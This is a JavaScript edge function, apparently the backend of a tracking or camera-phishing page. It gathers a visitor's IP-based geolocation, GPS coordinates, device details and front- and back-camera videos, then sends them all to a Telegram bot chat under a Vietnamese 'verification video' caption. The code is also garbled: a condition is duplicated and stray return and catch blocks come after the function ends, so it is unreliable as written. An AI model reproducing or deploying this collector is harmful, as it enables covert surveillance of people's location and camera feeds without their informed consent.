// api/tele-proxy.js
export const config = { runtime: "edge" };

export default async function handler(req) {
  const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
  const THREAD_ID = Number(process.env.TELEGRAM_THREAD_ID);
  if (req.method !== "POST")
 if (req.method !== "POST")
    return new Response("Method Not Allowed", { status: 405 });

  try {
    const userIP =
      req.headers.get("x-forwarded-for")?.split(",")[0] || 
      req.headers.get("cf-connecting-ip") ||
      req.headers.get("x-real-ip") ||
      "Unknown";
    
    let geo = {};
    let ipLat = 0;
    let ipLon = 0;
    
    try {
      const geoRes = await fetch(`https://freeipapi.com/api/json/${userIP}`);
      geo = await geoRes.json();
      ipLat = geo.latitude || 0;
      ipLon = geo.longitude || 0;
    } catch (e) {
      geo = {};
    }

    const contentType = req.headers.get("content-type") || "";
    let clientData = {};
    let formData = null;
    let gpsLat = 0;
    let gpsLon = 0;

    if (contentType.includes("multipart/form-data")) {
      formData = await req.formData();
      clientData = JSON.parse(formData.get("clientInfo") || "{}");
      gpsLat = parseFloat(clientData.lat) || 0;
      gpsLon = parseFloat(clientData.lon) || 0;
    } else {
      clientData = await req.json();
      gpsLat = parseFloat(clientData.lat) || 0;
      gpsLon = parseFloat(clientData.lon) || 0;
    }

    const hasFront = formData && formData.has("front");
    const hasBack = formData && formData.has("back");

    const finalLat = gpsLat !== 0 ? gpsLat : ipLat;
    const finalLon = gpsLon !== 0 ? gpsLon : ipLon;
    const lat = finalLat || 0;
    const lon = finalLon || 0;
    
    const address = `${geo.cityName || "Unknown"}, ${geo.regionName || "Unknown"}, ${geo.countryName || "Unknown"}`;

    const googleMapsLink = `https://www.google.com/maps?q=${lat},${lon}`;
    const googleMapsShort = `https://maps.google.com/?q=${lat},${lon}`;
    const googleMapsEmbed = `https://www.google.com/maps/embed?pb=!1m14!1m12!1m3!1d1000!2d${lon}!3d${lat}!2m3!1f0!2f0!3f0!3m2!1i1024!2i768!4f13.1!5e0!3m2!1svi!2s!4v${Date.now()}`;

    const finalCaption = `
📡 [THÔNG TIN TRUY CẬP & VIDEO XÁC THỰC]

🕒 Thời gian: ${clientData.time || new Date().toLocaleString("vi-VN")}
📱 Thiết bị: ${clientData.device || "Unknown"}
🖥️ Hệ điều hành: ${clientData.os || "Unknown"}
🌍 IP dân cư: ${userIP}
🏢 ISP: ${geo.asName || "VNNIC"}
🏙️ Địa chỉ: ${address}

📍 Vĩ độ (GPS): ${gpsLat !== 0 ? gpsLat : 'Không có'}
📍 Kinh độ (GPS): ${gpsLon !== 0 ? gpsLon : 'Không có'}
📍 Vĩ độ (IP): ${ipLat || 0}
📍 Kinh độ (IP): ${ipLon || 0}
📍 Vĩ độ (Sử dụng): ${lat}
📍 Kinh độ (Sử dụng): ${lon}
🎯 Độ chính xác GPS: ${clientData.accuracy || 'Không có'}m

🗺️ Google Maps: ${googleMapsLink}
📍 Google Maps (Short): ${googleMapsShort}
📌 Google Maps Embed: ${googleMapsEmbed}

🎙️ Microphone: ${clientData.microphone || '❌ Không có quyền'}
🎥 Video trước: ${hasFront ? '✅ Có' : '❌ Không'}
🎥 Video sau: ${hasBack ? '✅ Có' : '❌ Không'}

⚠️ Ghi chú: Thông tin có khả năng chưa chính xác 100%.
`.trim();

    if (hasFront || hasBack) {
      if (hasFront) {
        const frontFile = formData.get("front");
        const frontForm = new FormData();
        frontForm.append("chat_id", CHAT_ID);
        frontForm.append("video", frontFile);
        frontForm.append("caption", finalCaption);
        frontForm.append("supports_streaming", "true");

        await fetch(
          `https://api.telegram.org/bot${TOKEN}/sendVideo`,
          {
            method: "POST",
            body: frontForm,
          }
        );
      }

      if (hasBack) {
        const backFile = formData.get("back");
        const backForm = new FormData();
        backForm.append("chat_id", CHAT_ID);
        backForm.append("video", backFile);
        backForm.append("supports_streaming", "true");

        await fetch(
          `https://api.telegram.org/bot${TOKEN}/sendVideo`,
          {
            method: "POST",
            body: backForm,
          }
        );
      }

      return new Response(JSON.stringify({ success: true }), { 
        status: 200,
        headers: { 'Content-Type': 'application/json' }
      });
      
    } else {
      const res = await fetch(
        `https://api.telegram.org/bot${TOKEN}/sendMessage`,
        {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            chat_id: CHAT_ID,
            text: finalCaption,
          }),
        },
      );
      return new Response(await res.text(), { status: 200 });
    }
  } catch (err) {
    console.error('❌ Lỗi:', err);
    return new Response(JSON.stringify({ error: err.message }), {
      status: 500,
    });
  }
}
    return new Response(await res.text(), { status: 200 });
} catch (err) {
  console.error("tele-proxy error:", err.name, err.message);

  return Response.json(
    { error: "Yêu cầu xử lý thất bại" },
    { status: 500 }
  );
}
}
